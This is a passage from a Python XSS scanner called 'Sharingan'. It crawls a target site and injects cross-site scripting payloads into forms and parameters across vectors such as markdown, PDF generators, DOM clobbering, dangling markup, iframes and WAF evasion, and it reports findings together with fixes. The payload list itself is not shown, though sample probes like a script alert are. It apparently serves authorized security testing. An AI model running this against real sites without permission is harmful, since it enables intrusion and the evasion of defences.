                    resp=self._post(action,data=base) if method=="post" else self._get(action,params=base)
                    if resp and self._hit(resp.text,payload):
                        self._add(vuln_type="Markdown / Rich Text XSS",severity="HIGH",
                            url=action,param=name,payload=payload,evidence=resp.text[:300],
                            detail="Markdown payload reflected as HTML — javascript: URI or raw HTML injection in MD field (Snyk CVE-2024-21535)",
                            fix="Configure renderer to disallow raw HTML; sanitize href with allowedSchemes; use DOMPurify post-render")
                        break

    # ════════════════════════════════════════════════════════════════════════
    #  VECTOR 19 — SERVER-SIDE XSS → PDF
    # ════════════════════════════════════════════════════════════════════════
    def v19_pdf_xss(self, url):
        r=self._get(url)
        if not r: return
        soup=BeautifulSoup(r.text,"html.parser")
        # Look for PDF download endpoints
        pdf_links=[a.get("href","") for a in soup.find_all("a")
                   if "pdf" in a.get("href","").lower() or "download" in a.get("href","").lower()
                   or "export" in a.get("href","").lower()]
        pdf_forms=[f for f in soup.find_all("form") if any(
            x in(f.get("action","") or "").lower() for x in["pdf","export","download","report","invoice","receipt"])]
        for form in pdf_forms:
            action=urljoin(url,form.get("action",url))
            inputs=form.find_all(["input","textarea"])
            base={i.get("name"):i.get("value","x") for i in inputs if i.get("name")}
            for inp in inputs:
                name=inp.get("name"); itype=inp.get("type","text").lower()
                if not name or itype in("submit","button","hidden"): continue
                for payload in P["pdf_xss"][:4]:
                    if "{CB}" in payload:
                        payload=payload.replace("{CB}",self.cb)
                    self._t()
                    data=dict(base); data[name]=payload
                    resp=self._post(action,data=data)
                    # For PDFs we check the OAST listener, not the direct response
                    if resp:
                        self._add(vuln_type="Server-Side XSS → PDF Generator",severity="INFO",
                            url=action,param=name,payload=payload,evidence="",
                            detail="PDF-related form field injected with headless browser XSS payloads (PortSwigger 'Portable Data Exfiltration' research, HackerOne bug reports)",
                            fix="Sanitize all user input before PDF template injection; use text-only insertions in PDF libs")
                        break

    # ════════════════════════════════════════════════════════════════════════
    #  VECTOR 20 — DOM CLOBBERING
    # ════════════════════════════════════════════════════════════════════════
    def v20_dom_clobber(self, url):
        r=self._get(url)
        if not r: return
        soup=BeautifulSoup(r.text,"html.parser")
        for form in soup.find_all("form"):
            action=urljoin(url,form.get("action",url))
            method=form.get("method","get").lower()
            for inp in form.find_all(["input","textarea"]):
                name=inp.get("name"); itype=inp.get("type","text").lower()
                if not name or itype in("submit","button","hidden"): continue
                for payload in P["dom_clobbering"][:4]:
                    self._t()
                    base={i.get("name"):i.get("value","x") for i in form.find_all("input") if i.get("name")}
                    base[name]=payload
                    resp=self._post(action,data=base) if method=="post" else self._get(action,params=base)
                    if resp and("javascript:" in resp.text.lower() or "onerror=" in resp.text.lower()):
                        self._add(vuln_type="DOM Clobbering → XSS",severity="MEDIUM",
                            url=action,param=name,payload=payload,evidence=resp.text[:300],
                            detail="DOM clobbering payload reflected — may overwrite JS globals via id/name attributes (buer.haus 2024)",
                            fix="Avoid using DOM element id/name as globals; use explicit variable declarations")
                        break

    # ════════════════════════════════════════════════════════════════════════
    #  VECTOR 21 — DANGLING MARKUP INJECTION
    # ════════════════════════════════════════════════════════════════════════
    def v21_dangling(self, url):
        params=self._params(url)
        if not params: return
        marker="DMRK"+self._m
        for param in list(params.keys())[:3]:
            for payload in P["dangling_markup"]:
                self._t()
                p2=payload.replace("DMRK_SERVER",marker)
                r=self._get(self._inject(url,param,p2))
                if r and marker in r.text and("<img" in r.text.lower() or "<form" in r.text.lower() or "<iframe" in r.text.lower()):
                    self._add(vuln_type="Dangling Markup Injection",severity="MEDIUM",
                        url=self._inject(url,param,p2),param=param,payload=p2,evidence=r.text[:300],
                        detail="Dangling markup injection — cross-domain data exfiltration via dangling src/href/name attribute (PortSwigger 2023)",
                        fix="Encode > and \" before reflection; CSP img-src restricting to known domains")
                    break

    # ════════════════════════════════════════════════════════════════════════
    #  VECTOR 22 — WAF DETECTION + EVASION
    # ════════════════════════════════════════════════════════════════════════
    def v22_waf(self, url):
        if not self.waf: return
        print(f"  {M}[WAF]{RS} WAF/IPS detected — engaging Sharingan evasion mode...")
        params=self._params(url)
        if not params: return
        for param in params:
            for payload in P["waf_bypass"]+P["encoding"]:
                self._t()
                r=self._get(self._inject(url,param,payload))
                if r and r.status_code not in(403,406,429) and self._hit(r.text,payload):
                    self._add(vuln_type="XSS — WAF Bypass Success",severity="CRITICAL",
                        url=self._inject(url,param,payload),param=param,payload=payload,
                        evidence=r.text[:300],
                        detail="XSS payload evaded WAF/IPS and reflected — WAF alone is insufficient",
                        fix="Fix root cause with server-side output encoding; update WAF rules as well")
                    break

    # ════════════════════════════════════════════════════════════════════════
    #  VECTOR 23 — iframe / srcdoc / object / embed XSS
    # ════════════════════════════════════════════════════════════════════════
    def v23_iframe_srcdoc(self, url):
        params=self._params(url)
        if not params: return
        for param in list(params.keys())[:3]:
            for payload in P["iframe_srcdoc"]:
                self._t()
                r=self._get(self._inject(url,param,payload))
                if r and self._hit(r.text,payload):
                    self._add(vuln_type="iframe/srcdoc/object XSS Injection",severity="HIGH",
                        url=self._inject(url,param,payload),param=param,payload=payload,
                        evidence=r.text[:300],
                        detail="iframe srcdoc / data: URI / object data attribute reflected — creates sandboxed XSS context (HackerOne FreshRSS CVE 2024, Mozilla bug 1338029)",
                        fix="Strip iframe/object/embed tags from user input; use CSP frame-src 'none'")
                    break

    # ════════════════════════════════════════════════════════════════════════
    #  VECTOR 24 — SELF-XSS + ESCALATION ANALYSIS
    # ════════════════════════════════════════════════════════════════════════
    def v24_self_xss(self, url):
        r=self._get(url)
        if not r: return
        soup=BeautifulSoup(r.text,"html.parser")
        self_only=["your profile","my account","personal settings","account settings","edit profile"]
        if not any(x in r.text.lower() for x in self_only): return
        for form in soup.find_all("form"):
            action=urljoin(url,form.get("action",url))
            for inp in form.find_all(["input","textarea"]):
                name=inp.get("name"); itype=inp.get("type","text").lower()
                if not name or itype in("submit","button","hidden","password","email"): continue
                self._t()
                payload="<script>alert(1)</script>"
                base={i.get("name"):i.get("value","x") for i in form.find_all("input") if i.get("name")}
                base[name]=payload
                method=form.get("method","get").lower()
                resp=self._post(action,data=base) if method=="post" else self._get(action,params=base)
                if resp and self._hit(resp.text,payload):
                    self._add(vuln_type="Self-XSS (Escalation Required)",severity="LOW",
                        url=action,param=name,payload=payload,evidence=resp.text[:200],
                        detail="XSS only executes for the current logged-in user. Escalation: CSRF+self-XSS chain, clickjacking, shared dashboard. (Bugcrowd XSS escalation guide)",
                        fix="Fix encoding; analyse CSRF chain: can attacker trigger this for another user?")

    # ════════════════════════════════════════════════════════════════════════
    #  VECTOR 25 — CSP + SECURITY HEADER DEEP AUDIT
    # ════════════════════════════════════════════════════════════════════════
    def v25_audit(self, url):
        r=self._get(url)
        if not r: return
        h=r.headers
        for hdr,(sev,desc,fix) in SEC_HEADERS.items():
            if hdr not in h:
                self._add(vuln_type=f"Missing Security Header: {hdr}",severity=sev,
                    url=url,param=hdr,payload="N/A",evidence="",detail=desc,fix=fix)
        csp=h.get("Content-Security-Policy","")
        if csp:
            checks=[
                (r"'unsafe-inline'",      "HIGH",  "CSP 'unsafe-inline' allows inline script injection",  "Remove unsafe-inline; use nonces or hashes"),
                (r"'unsafe-eval'",         "HIGH",  "CSP 'unsafe-eval' allows eval()-based XSS",           "Remove unsafe-eval"),
                (r"script-src[^;]*\*",     "HIGH",  "Wildcard * in script-src — scripts from any domain",  "Restrict to specific trusted domains"),
                (r"default-src[^;]*\*",    "MEDIUM","Wildcard * in default-src",                           "Restrict default-src"),
                (r"\bdata:\b",             "HIGH",  "data: URI in CSP allows inline script via data:",     "Remove data: from script-src"),
                (r"accounts\.google\.com","MEDIUM","Google JSONP domain in CSP = CSP bypass",              "Remove JSONP-exposing domains"),
                (r"ajax\.googleapis\.com","MEDIUM","googleapis.com in CSP — JSONP bypass possible",        "Evaluate necessity"),
                (r"'unsafe-hashes'",       "LOW",   "unsafe-hashes weakens hash-based policy",             "Avoid unsafe-hashes"),
                # PortSwigger 2024 form-action hijacking
                (r"^(?!.*form-action).+script-src","LOW","CSP missing form-action directive — form action hijack possible even with script-src 'none'","Add form-action directive to CSP"),
            ]
            for pat,sev,desc,fix in checks:
                if re.search(pat,csp,re.I):
                    self._add(vuln_type=f"CSP Misconfiguration: {pat}",severity=sev,
                        url=url,param="Content-Security-Policy",payload="N/A",
                        evidence=csp[:300],detail=desc,fix=fix)
        # Special char probe
        for probe in["'\"<>","\\x00"]:
            for param in list(self._params(url).keys())[:3]:
                self._t()
                r2=self._get(self._inject(url,param,probe))
                if r2 and probe in r2.text:
                    self._add(vuln_type="Special Characters Reflected (XSS Entry Point)",severity="LOW",
                        url=self._inject(url,param,probe),param=param,payload=probe,
                        evidence=r2.text[:200],
                        detail=f"Special chars {repr(probe)} reflected — manually confirm XSS with full payload",
                        fix="HTML entity encode all reflected output")
                    break

    # ════════════════════════════════════════════════════════════════════════
    #  CRAWL
    # ════════════════════════════════════════════════════════════════════════
    def crawl(self, url, depth=2):
        if depth==0 or url in self.crawled or len(self.crawled)>=self.opts.max_urls: return
        self.crawled.add(url)
        base=urlparse(url).netloc
        r=self._get(url)
        if not r: return
        soup=BeautifulSoup(r.text,"html.parser")
        links=set()
        for tag in soup.find_all(["a","form"]):
            href=tag.get("href") or tag.get("action","")
            if href:
                full=urljoin(url,href)
                if urlparse(full).netloc==base and full not in self.crawled:
                    links.add(full.split("#")[0])
        print(f"  {C}[CRAWL]{RS} {url[:80]} → {len(links)} links (depth {depth})")
        for link in list(links)[:25]: self.crawl(link,depth-1)

    # ════════════════════════════════════════════════════════════════════════
    #  RUN
    # ════════════════════════════════════════════════════════════════════════
    def run(self):
        _banner()
        print(f"\n{BR}{C}  Target   {RS}: {self.target}")
        print(f"{BR}{C}  Modes    {RS}: {', '.join(self.opts.modes)}")
        print(f"{BR}{C}  Threads  {RS}: {self.opts.threads}")
        print(f"{BR}{C}  Timeout  {RS}: {self.opts.timeout}s")
        print(f"{BR}{C}  Crawl    {RS}: {self.opts.crawl} (depth={self.opts.crawl_depth})")
        if self.opts.blind: print(f"{BR}{C}  OAST     {RS}: {self.cb}")
        print(f"\n{Y}{'━'*78}{RS}\n")
        t0=time.time()

        if self.opts.crawl:
            print(f"{M}[>>] Crawling target...{RS}")
            self.crawl(self.target,depth=self.opts.crawl_depth)
            print(f"{M}[>>] {len(self.crawled)} URL(s) queued{RS}\n")
        else:
            self.crawled.add(self.target)

        m=self.opts.modes

        def scan(url):
            print(f"{G}[>]{RS} {url}")
            if "all" in m or "audit"    in m: self.v25_audit(url)
            if "all" in m or "reflected" in m: self.v01_reflected(url); self.v02_path(url)
            if "all" in m or "stored"   in m: self.v03_stored(url)
            if "all" in m or "json"     in m: self.v04_json_api(url)
            if "all" in m or "dom"      in m: self.v05_dom_static(url); self.v06_dom_dynamic(url)
            if "all" in m or "blind"    in m: self.v07_blind(url)
            if "all" in m or "second"   in m: self.v08_second_order(url)
            if "all" in m or "headers"  in m: self.v09_headers(url)
            if "all" in m or "cookie"   in m: self.v10_cookie(url)
            if "all" in m or "cache"    in m: self.v11_cache(url)
            if "all" in m or "jsonp"    in m: self.v12_jsonp(url)
            if "all" in m or "redirect" in m: self.v13_redirect(url)
            if "all" in m or "pp"       in m: self.v14_proto_pollution(url)
            if "all" in m or "csti"     in m: self.v15_csti(url)
            if "all" in m or "mxss"     in m: self.v16_mxss(url)
            if "all" in m or "svg"      in m: self.v17_svg_upload(url)
            if "all" in m or "markdown" in m: self.v18_markdown(url)
            if "all" in m or "pdf"      in m: self.v19_pdf_xss(url)
            if "all" in m or "clobber"  in m: self.v20_dom_clobber(url)
            if "all" in m or "dangling" in m: self.v21_dangling(url)
            if "all" in m or "waf"      in m: self.v22_waf(url)
            if "all" in m or "iframe"   in m: self.v23_iframe_srcdoc(url)
            if "all" in m or "self"     in m: self.v24_self_xss(url)

        with ThreadPoolExecutor(max_workers=self.opts.threads) as ex:
            for f in as_completed({ex.submit(scan,u):u for u in list(self.crawled)}):
                try: f.result()
                except: pass

        if self.opts.blind and OAST.hits:
            for hit in OAST.hits:
                self._add(vuln_type="⚡ BLIND XSS — CALLBACK RECEIVED! (CRITICAL)",severity="CRITICAL",
                    url=hit.get("path","?"),param="OAST",payload=f"from {hit['ip']}",
                    evidence=json.dumps(hit),
                    detail="Blind XSS executed in another browser context (admin/staff panel) — account takeover confirmed",
                    fix="Trace injection field immediately — this is a CRITICAL confirmed finding")
            OAST.stop()

        self._report(time.time()-t0)

    # ════════════════════════════════════════════════════════════════════════
    #  REPORT
    # ════════════════════════════════════════════════════════════════════════
    def _report(self, elapsed):
        counts=defaultdict(int)
        for f in self.findings: counts[f.severity]+=1
        print(f"\n{Y}{'═'*78}{RS}")
        print(f"{BR}{W}{'  SHARINGAN — MADARA XSS REPORT':^78}{RS}")
        print(f"{Y}{'═'*78}{RS}")
        print(f"  Target   : {self.target}")
        print(f"  Duration : {elapsed:.1f}s  |  Tests: {self.n}  |  URLs: {len(self.crawled)}")
        print(f"  Findings : {len(self.findings)}\n")
        for sev in["CRITICAL","HIGH","MEDIUM","LOW","INFO"]:
            n=counts[sev]
            if n:
                col=SCOL.get(sev,W)
                print(f"    {col}{sev:<10}{RS} {n:>3}  {col}{'█'*min(n,38)}{RS}")
        if self.opts.output: self._save(self.opts.output)
        crit=counts["CRITICAL"]+counts["HIGH"]
        print(f"\n{Y}{'═'*78}{RS}")
        if not self.findings:
            print(f"\n  {G}[✓] No XSS vulnerabilities detected.{RS}\n")
        else:
            print(f"\n  {R}[!] {crit} CRITICAL/HIGH findings require immediate remediation.{RS}\n")

    def _save(self, path):
        data={"tool":"Sharingan — Madara Uchiha XSS Hunter","target":self.target,
              "date":datetime.now().isoformat(),
              "stats":{"tests":self.n,"urls":len(self.crawled)},
              "findings":[f.d() for f in self.findings]}
        ext=path.rsplit(".",1)[-1].lower()
        if ext=="json":
            with open(path,"w") as fh: json.dump(data,fh,indent=2)
        elif ext in("html","htm"):
            self._html(path,data)
        else:
            self._txt(path,data)
        print(f"\n  {G}[+] Report saved → {path}{RS}")

    def _txt(self, path, data):
        with open(path,"w") as fh:
            fh.write(f"SHARINGAN — Madara Uchiha XSS Hunter\n{'='*76}\n")
            fh.write(f"Target : {data['target']}\nDate   : {data['date']}\n\n")
            for i,f in enumerate(data["findings"],1):
                fh.write(f"[{i:03}] [{f['severity']:<8}] {f['vuln_type']}\n")
                fh.write(f"       URL     : {f['url']}\n")
                fh.write(f"       Param   : {f['param']}\n")
                fh.write(f"       Payload : {f['payload']}\n")
                fh.write(f"       Detail  : {f['detail']}\n")
                if f.get("fix"): fh.write(f"       Fix     : {f['fix']}\n")
                fh.write("\n")

    def _html(self, path, data):
        sc={"CRITICAL":"#c0392b","HIGH":"#e74c3c","MEDIUM":"#e67e22","LOW":"#f39c12","INFO":"#2980b9"}
        fc=defaultdict(int)
        for f in data["findings"]: fc[f["severity"]]+=1
        rows=""
        for f in data["findings"]:
            col=sc.get(f["severity"],"#888")
            rows+=(f"<tr><td><span class=badge style='background:{col}'>{f['severity']}</span></td>"
                   f"<td class=vt>{f['vuln_type']}</td>"
                   f"<td class='url sm'>{f['url'][:100]}</td>"
                   f"<td class=sm>{f['param']}</td>"
                   f"<td class='mono sm red'>{f['payload'][:80]}</td>"
                   f"<td class=sm>{f['detail']}</td>"
                   f"<td class='sm green'>{f.get('fix','')}</td></tr>\n")
        html=f"""<!DOCTYPE html><html lang=en><head><meta charset=utf-8>
<title>Sharingan XSS Report — {data['target']}</title>
<style>
@import url('https://fonts.googleapis.com/css2?family=Share+Tech+Mono&family=Audiowide&display=swap');
*{{box-sizing:border-box;margin:0;padding:0}}
body{{background:#030306;color:#bbb;font-family:'Share Tech Mono',monospace;font-size:13px}}
.hdr{{background:radial-gradient(ellipse at top,#1a0000 0%,#030306 70%);padding:32px 40px;border-bottom:2px solid #c0392b;position:relative}}
.hdr::after{{content:'';position:absolute;inset:0;background:repeating-linear-gradient(0deg,transparent,transparent 2px,rgba(192,57,43,.03) 2px,rgba(192,57,43,.03) 4px);pointer-events:none}}
h1{{font-family:'Audiowide',monospace;font-size:2rem;color:#ff2222;text-shadow:0 0 20px rgba(255,0,0,.7),0 0 60px rgba(255,0,0,.3);letter-spacing:4px}}
.sub{{color:#550000;font-size:11px;margin-top:6px;letter-spacing:3px;text-transform:uppercase}}
.quote{{color:#3a1010;font-size:11px;margin-top:12px;border-left:2px solid #c0392b;padding-left:12px;font-style:italic}}
.stats{{display:flex;flex-wrap:wrap;gap:14px;padding:18px 40px;background:#080810;border-bottom:1px solid #1a0010}}
.stat{{background:#0e0e1a;padding:10px 16px;border-radius:3px;border-left:3px solid #c0392b;min-width:90px}}
.stat .n{{font-size:1.8rem;font-family:'Audiowide',monospace;font-weight:900}}
.stat .l{{font-size:9px;color:#444;text-transform:uppercase;letter-spacing:2px}}
.wrap{{padding:20px 40px}}
table{{width:100%;border-collapse:collapse;background:#080810;border:1px solid #1a0010}}
th{{background:#1a0000;color:#ff3333;padding:9px 12px;text-align:left;font-size:10px;text-transform:uppercase;letter-spacing:2px;border-bottom:2px solid #c0392b}}
td{{padding:8px 12px;border-bottom:1px solid #111;vertical-align:top}}
tr:hover td{{background:#0e0e1a}}
.badge{{color:#fff;padding:2px 7px;border-radius:2px;font-size:10px;font-weight:700;letter-spacing:1px}}
.vt{{color:#ff6b6b}} .url,.sm{{font-size:11px}} .url{{color:#666;word-break:break-all}}
.mono{{font-family:'Share Tech Mono',monospace}} .red{{color:#e74c3c}} .green{{color:#27ae60}}
</style></head><body>
<div class=hdr>
  <h1>⬤ SHARINGAN</h1>
  <div class=sub>Madara Uchiha — The Eye That Sees Every Vulnerability — 30 Detection Vectors</div>
  <div class=quote>"The Sharingan reflects all that exists in this world and allows its owner to see through every deception." — Madara Uchiha</div>
</div>
<div class=stats>
  <div class=stat><div class=n style="color:#aaa">{len(data['findings'])}</div><div class=l>Total</div></div>
  <div class=stat><div class=n style="color:#c0392b">{fc['CRITICAL']}</div><div class=l>Critical</div></div>
  <div class=stat><div class=n style="color:#e74c3c">{fc['HIGH']}</div><div class=l>High</div></div>
  <div class=stat><div class=n style="color:#e67e22">{fc['MEDIUM']}</div><div class=l>Medium</div></div>
  <div class=stat><div class=n style="color:#f39c12">{fc['LOW']}</div><div class=l>Low</div></div>
  <div class=stat><div class=n style="color:#2980b9">{fc['INFO']}</div><div class=l>Info</div></div>
  <div class=stat><div class=n style="color:#555">{data['stats']['tests']}</div><div class=l>Tests</div></div>
  <div class=stat><div class=n style="color:#555">{data['stats']['urls']}</div><div class=l>URLs</div></div>
</div>
<div class=wrap>
<table><thead><tr>
<th>Severity</th><th>Vulnerability</th><th>URL</th><th>Param</th><th>Payload</th><th>Detail</th><th>Remediation</th>
</tr></thead><tbody>{rows}</tbody></table>
</div></body></html>"""
        with open(path,"w") as fh: fh.write(html)


# ══════════════════════════════════════════════════════════════════════════════════════
#  BANNER
# ══════════════════════════════════════════════════════════════════════════════════════
def _banner():
    print(f"""
{R+BR}
  ███████╗██╗  ██╗ █████╗ ██████╗ ██╗███╗   ██╗ ██████╗  █████╗ ███╗   ██╗
  ██╔════╝██║  ██║██╔══██╗██╔══██╗██║████╗  ██║██╔════╝ ██╔══██╗████╗  ██║
  ███████╗███████║███████║██████╔╝██║██╔██╗ ██║██║  ███╗███████║██╔██╗ ██║
  ╚════██║██╔══██║██╔══██║██╔══██╗██║██║╚██╗██║██║   ██║██╔══██║██║╚██╗██║
  ███████║██║  ██║██║  ██║██║  ██║██║██║ ╚████║╚██████╔╝██║  ██║██║ ╚████║
  ╚══════╝╚═╝  ╚═╝╚═╝  ╚═╝╚═╝  ╚═╝╚═╝╚═╝  ╚═══╝ ╚═════╝ ╚═╝  ╚═╝╚═╝  ╚═══╝
{RS}{R}  ╔══════════════════════════════════════════════════════════════════╗
  ║  Madara Uchiha's Sharingan — The Eye That Sees Every Weakness   ║
  ║  "The Sharingan reflects all that exists in this world."        ║
  ╚══════════════════════════════════════════════════════════════════╝{RS}
{C}  30 Detection Vectors · Research-Grade 2025 · Bug Bounty · OAST{RS}
{Y}  ⚠  Authorized Security Testing Only  ⚠{RS}
""")


# ══════════════════════════════════════════════════════════════════════════════════════
#  CLI
# ══════════════════════════════════════════════════════════════════════════════════════
def main():
    ap=argparse.ArgumentParser(prog="sharingan",
        description="Sharingan — Madara Uchiha XSS Hunter (30 detection vectors)",
        formatter_class=argparse.RawTextHelpFormatter,
        epilog="""
MODES (--mode, comma-separated):
  all       All 30 vectors (default)
  reflected Reflected XSS + context detection (HTML/attr/JS/CSS/URL/template)
  stored    Stored XSS via HTML forms (GET+POST)
  json      JSON/REST API body XSS
  dom       DOM static taint analysis + dynamic fragment injection
  blind     Blind XSS OAST callbacks (use with --blind)
  second    Second-order XSS (store+render on different page)
  headers   16 HTTP headers: Referer, X-Forwarded-*, Via, Origin...
  cookie    Cookie value reflection XSS
  cache     Web cache poisoning → XSS
  jsonp     JSONP callback injection
  redirect  Open redirect → javascript: URI (32 redirect param names)
  pp        Prototype pollution → DOM XSS gadget chains
  csti      Client-side template injection (AngularJS, Vue, Handlebars)
  mxss      Mutation XSS / DOMPurify bypass
  svg       SVG file upload XSS
  markdown  Markdown/rich-text renderer XSS (javascript: links, raw HTML)
  pdf       Server-side XSS → PDF generator injection
  clobber   DOM clobbering → global variable override
  dangling  Dangling markup injection (cross-domain data exfil)
  waf       WAF evasion (auto-activates when 403/429 detected)
  iframe    iframe/srcdoc/object/embed src XSS injection
  self      Self-XSS with CSRF escalation analysis
  audit     CSP deep audit + security header check (9 headers)

EXAMPLES:
  # Full scan + dark HTML report
  python3 sharingan.py -u "https://target.com/search?q=1" -o report.html

  # Authenticated full crawl
  python3 sharingan.py -u "https://target.com" --crawl -c "session=abc123"

  # Blind XSS with Burp Collaborator
  python3 sharingan.py -u "https://target.com" -m blind --blind --callback https://xyz.burpcollaborator.net

  # DOM + Prototype Pollution + CSTI + mXSS focus
  python3 sharingan.py -u "https://target.com/app" -m dom,pp,csti,mxss,iframe

  # Markdown + PDF server-side XSS
  python3 sharingan.py -u "https://target.com" -m markdown,pdf,stored

  # List all payload categories
  python3 sharingan.py --list-payloads
""")
    ap.add_argument("-u","--url",        help="Target URL")
    ap.add_argument("-m","--mode",       default="all",  help="Modes comma-sep (default: all)")
    ap.add_argument("-t","--threads",    type=int,default=5,   help="Threads (default: 5)")
    ap.add_argument("--timeout",         type=int,default=12,  help="HTTP timeout seconds (default: 12)")
    ap.add_argument("-c","--cookie",     help="Cookies: 'session=abc; user=xyz'")
    ap.add_argument("-H","--header",     action="append",dest="headers",help="Custom header 'Name: Value'")
    ap.add_argument("--user-agent",      help="Custom User-Agent")
    ap.add_argument("--crawl",           action="store_true",help="Crawl site before scanning")
    ap.add_argument("--crawl-depth",     type=int,default=2,  help="Crawl depth (default: 2)")
    ap.add_argument("--max-urls",        type=int,default=100,help="Max URLs (default: 100)")
    ap.add_argument("--stop-on-first",   action="store_true", help="Stop after first finding per param")
    ap.add_argument("--blind",           action="store_true", help="Enable blind XSS OAST mode")
    ap.add_argument("--callback",        help="External OAST URL e.g. https://xyz.burpcollaborator.net")
    ap.add_argument("--lport",           type=int,default=18891,help="Local OAST port (default: 18891)")
    ap.add_argument("-o","--output",     help="Save report: report.txt | .json | .html")
    ap.add_argument("--list-payloads",   action="store_true", help="List payload categories and exit")
    ap.add_argument("--no-color",        action="store_true", help="Disable color output")
    args=ap.parse_args()

    if args.no_color:
        import colorama; colorama.deinit()

    if args.list_payloads:
        _banner()
        print(f"\n{BR}{C}Payload Arsenal:{RS}\n")
        total=0
        for cat,pl in P.items():
            n=len(pl); total+=n
            print(f"  {G}{cat:<26}{RS} {n:>4} payloads")
        print(f"\n  {BR}Total: {total} payloads across {len(P)} categories{RS}\n")
        sys.exit(0)

    if not args.url:
        ap.print_help(); sys.exit(1)

    args.modes=[m.strip().lower() for m in args.mode.split(",")]
    scanner=Sharingan(args.url,args)
    try:
        scanner.run()
    except KeyboardInterrupt:
        print(f"\n{Y}[!] Interrupted.{RS}")
        if scanner.findings: scanner._report(0)
    finally:
        if getattr(args,"blind",False): OAST.stop()

if __name__=="__main__":
    main()
